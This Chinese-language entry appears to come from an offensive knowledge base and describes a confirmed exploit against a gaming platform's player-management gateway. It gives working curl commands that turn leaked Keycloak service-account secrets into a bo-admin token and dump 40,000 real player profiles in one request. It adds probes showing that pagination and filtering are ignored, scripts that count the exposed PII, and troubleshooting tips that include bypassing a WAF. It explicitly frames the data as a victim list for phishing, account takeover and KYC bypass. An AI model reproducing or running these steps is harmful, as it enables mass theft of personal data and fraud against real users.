# PAM 网关 /profiles/v1/profiles 全量玩家档案导出（bo-admin 服务账号，无分页 / 无对象级授权）

> 状态：已实证。单个 GET 返回生产租户下 40,000 条真实玩家档案（60,254,844 字节）。
> 与「按 UUID 读钱包」那条（Keycloak 服务账号 → PAM /wallets，kb id=1041）是**不同的暴露面**：那条是逐 UUID 的对象级越权读，本条是**一次性全量拉取**，接口连分页都不做。

## 0. 适用面 / 前置条件

- 目标有 Keycloak（`keycloak.<env>.<brand>.pro` 或 `api.<brand>-prod/keycloak`），realm 已知或可用 `/.well-known/openid-configuration` 探测。
- 持有该 realm 内**仍有效**的 confidential client 服务账号凭据（`grant_type=client_credentials` 可用），secret 来自常见泄露面：dev `.env`、Vite `/static/@fs/` 任意文件读、git/CI、Django DEBUG settings、对象存储。**dev 与 prod 常复用同一 secret** —— dev 泄露即打通生产。
- JWT 的 `resource_access.<realm>.roles` 含后台角色（本例 `bo-admin`）。没有后台角色时下游会 403。
- PAM 网关形如 `api.<brand>-pam-prod.<tld>`；请求必须**同时**带：
  - `Authorization: Bearer <access_token>`
  - `X-Tenant-Id: <tenant>`（tenant 一般等于 realm 名或主品牌名）
- 合规：这一步等于把整库 PII 落到本地磁盘。只在授权范围内执行，导出后按敏感数据保管要求处理，别回传到公开位置。

## 1. 取令牌

```bash
KC=https://keycloak.<env>.<brand>.pro
curl -sS --noproxy '*' -X POST \
  "$KC/realms/<realm>/protocol/openid-connect/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=client_credentials' \
  --data-urlencode 'client_id=<CLIENT_ID>' \
  --data-urlencode 'client_secret=<REDACTED>'
```

期望 `HTTP 200` + `access_token`（本环境 `expires_in=900`）。解码 payload 确认角色：

```bash
python3 - <<'EOF'
import base64, json, os
t = os.environ["TOKEN"]
p = t.split('.')[1]; p += '=' * (-len(p) % 4)
d = json.loads(base64.urlsafe_b64decode(p))
print(json.dumps({
  "azp": d.get("azp"),
  "preferred_username": d.get("preferred_username"),
  "roles": d.get("resource_access", {}).get("<realm>", {}).get("roles"),
}, indent=2))
EOF
# 本环境：azp=middlelayer, preferred_username=service-account-middlelayer,
#         roles=["conversion-rates","bo-admin"]
```

阴性对照：换随机 secret 应 `401 invalid_client`；否则不能排除端点异常放行。

## 2. 一发拉全量（核心）

```bash
PAM=https://api.<brand>-pam-prod.<tld>
curl -sS --noproxy '*' --max-time 300 -D headers.txt -o profiles.json \
  "$PAM/profiles/v1/profiles" \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Tenant-Id: <tenant>"
```

期望响应头：

```
HTTP/2 200
x-allowed-authn: true
x-allowed-authz: true
x-operation-requires-step-up: false
content-type: application/json; charset=utf-8
server: Kestrel
content-length: <数千万字节>
```

响应体是**一个 JSON 数组**，直接 `jq 'length'`：

```bash
jq 'length' profiles.json        # 本环境 40000
```

> 60MB 级别下载，别用太短的 curl 超时；`--noproxy '*'` 必须加，系统代理会截断或返回代理页。

**判据：200 + `x-allowed-authz: true` + 数组长度等于租户玩家总数。**
不需要任何玩家账号、不需要 Cookie、不需要 UUID、不需要二次确认。

## 3. 证明「无分页 / 无过滤 / 无导出限额」

同一 token 加各种查询参数，比对字节数与条数（本环境全部一致，说明参数被忽略）：

```bash
for q in "" "?page=2" "?page[number]=2" "?page.number=2" \
         "?limit=1" "?per_page=1" "?search=zzz_nohit" "?filter=id eq null"; do
  curl -sS --noproxy '*' -o /dev/null \
    -w "%{http_code} %{size_download}\n" \
    "$PAM/profiles/v1/profiles$q" \
    -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
done
```

- 若 `?limit=1` 仍返回全量 → 无分页控制；
- 若 `?search=<不存在的串>` 仍返回全量 → 无过滤；
- 连续重放不出现 429 → 无速率/导出限制。

同理可对同前缀的其他列表资源（`/identity-management/v1/segments` 等）做同样的分页探测，但**先确认该前缀不在 403 名单里**。

## 4. 量化影响面（本地解析，只读）

```python
import json
d = json.load(open("profiles.json"))
print("records:", len(d))
def cnt(path):
    n = 0
    for r in d:
        cur = r
        for k in path.split("."):
            if not isinstance(cur, dict): cur = None; break
            cur = cur.get(k)
        if cur not in (None, "", [], {}): n += 1
    return n
for f in ["email", "bornOn", "addressStreet", "phone",
          "identifiers.taxId", "permissions.withdraw", "permissions.deposit"]:
    print(f, cnt(f))
```

本环境结果（用于判断口径，不要照抄到别处）：

| 字段 | 有值条数 |
|---|---|
| `email` | 39,999 / 40,000 |
| `bornOn`（出生日期） | 30,480 |
| `addressStreet`（街道地址） | 935 |
| `phone` | 922 |
| `identifiers.taxId`（税号） | 19 |
| `permissions.withdraw` | 大量为 true（**只是权限标记**） |

单条结构（值已脱敏）：

```json
{"id":"<uuid>","email":"<user>@<domain>","givenName":"<name>",
 "addressCountryAlpha2Code":"<CC>","bornOn":"<YYYY-MM-DD>",
 "permissions":{"deposit":true,"withdraw":true},
 "identifiers":{"taxId":"<REDACTED>"}}
```

落盘后请对导出文件做权限收口（`chmod 600`），并在报告里只引用统计数字与字段名，不复制原文 PII。

## 5. 必做阴性对照（区分「令牌+租户授权」与「网关整体放行」）

```bash
# a) 去掉 Authorization
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$PAM/profiles/v1/profiles" -H "X-Tenant-Id: <tenant>"
# 期望 403 + 10 字节 "forbidden"

# b) 去掉 X-Tenant-Id
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$PAM/profiles/v1/profiles" -H "Authorization: Bearer $TOKEN"
# 期望 401 + 10 字节

# c) 租户写错（其他品牌名 / 不存在的租户）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$PAM/profiles/v1/profiles" \
  -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: other-brand"
# 期望 401
```

三条对照齐了才能说「数据来自令牌+租户授权的真实返回」，而不是匿名放行或代理伪造的 200。

## 6. 边界：默认拒绝，别夸大

同一 token + 正确租户头，打相邻业务前缀：

```bash
for p in /payments/v1/transactions /audit-log/v1/events /kyc/v1/verifications \
         /payments/v1/zzz_not_a_route; do
  curl -sS --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}\n" \
    "$PAM$p" -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
done
# 本环境：全部 403 + 10 字节 "forbidden"，x-allowed-authz: false
```

- 连**不存在的路由**也是 403，说明网关是默认拒绝 + 白名单放行，不是全局放通。
- 因此影响面**仅限 `/profiles` 等白名单前缀的读**。
- **写面/资金面未取得**：不要因为 `permissions.withdraw=true` 就宣称能提现。出金需要 `payments` 写前缀或后台会话，这是另一个面。

## 7. 影响面判定

- 一次请求拿到全租户玩家身份库：邮箱、出生日期、街道地址、手机号、税号、姓名、国家码、营销归因、资金权限标记。
- 直接可用于：钓鱼/社工（邮箱+姓名+生日+地址四元组）、撞库与账号接管的用户名/邮箱字典、KYC 绕过（用真实生日/地址过弱校验）、以及定位高价值/可提现玩家。
- 规模上属于「整库导出」而非「逐条 IDOR」：没有分页、没有按调用者范围的过滤、没有导出审计阻断。
- 与钱包读面（kb 1041）组合：profiles 给身份与玩家 id，wallets 给余额，可把「谁有钱 + 怎么联系」拼成完整受害者清单。
- 与奖金写面（kb 1051）组合：若同一 token 命中 bonus 写前缀，则从「知道谁有钱」升级到「给他发钱」；但本条本身仍只是读。

## 8. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 401 + 10B `forbidden` | 漏 `X-Tenant-Id`，或租户名不是 realm/品牌名 | 从前端 bundle grep `X-Tenant-Id`，或试 realm 名与主品牌名两种 |
| 403 + 10B `forbidden` + `x-allowed-authz:false` | 服务账号缺该前缀角色，或端点不在白名单 | 解码 JWT 看 `resource_access.<realm>.roles`；换 1041 里已确认的 wallets/segments 路由验证 token 本身可用 |
| 401 `invalid_client` | client_id/secret 错，或 client 未开 service accounts | 回泄露面核对变量名；试 `client_secret_post` / `client_secret_basic` 两种传法 |
| 200 但返回 `{"isNotFound":true}` 之类的空壳 | 打成了对象级路径（缺 UUID） | 本条要的是**集合**端点 `/profiles/v1/profiles`，不要拼 id |
| 返回体被截断 / 9 字节怪响应 / 5xx | 系统代理污染或超时太短 | `--noproxy '*'`，`--max-time 300`，必要时分块读或落盘到本地再解析 |
| 解析报 JSON 错 | Content-Encoding 未解压或被代理改写 | `--compressed`，或 `-D headers.txt` 看 `content-encoding` / `content-length` |
| 令牌过期（`expires_in` 只有 300–900s） | client_credentials 无 refresh 语义 | 重新跑第 1 步取新 token |
| 429 / 连接被重置 | 有边缘限速或 WAF | 降低频率、直连真 IP（`--resolve`），别走共享代理出口 |

## 9. 与库内其他条目的关系

- 令牌来源与钱包读面：`keycloak-confidential-client-secret-client-credentials-pam-l`（kb id=1041）。
- 同令牌的奖金写面：`keycloak-service-account-bo-admin-pam-bonus-template-mint`（kb id=1051）。
- 自注册拿玩家 UUID / 会话：`pam-identity-register-unauth-keycloak-django-email-bind-sess`（kb id=1000）。
- 本条独立价值：**不需要任何 UUID、不需要遍历**，一条 GET 就是整库玩家档案；用于快速量化「这个租户有多少真实活跃玩家、PII 完整度如何」，并为后续社工/接管/资金面定位提供受害者清单。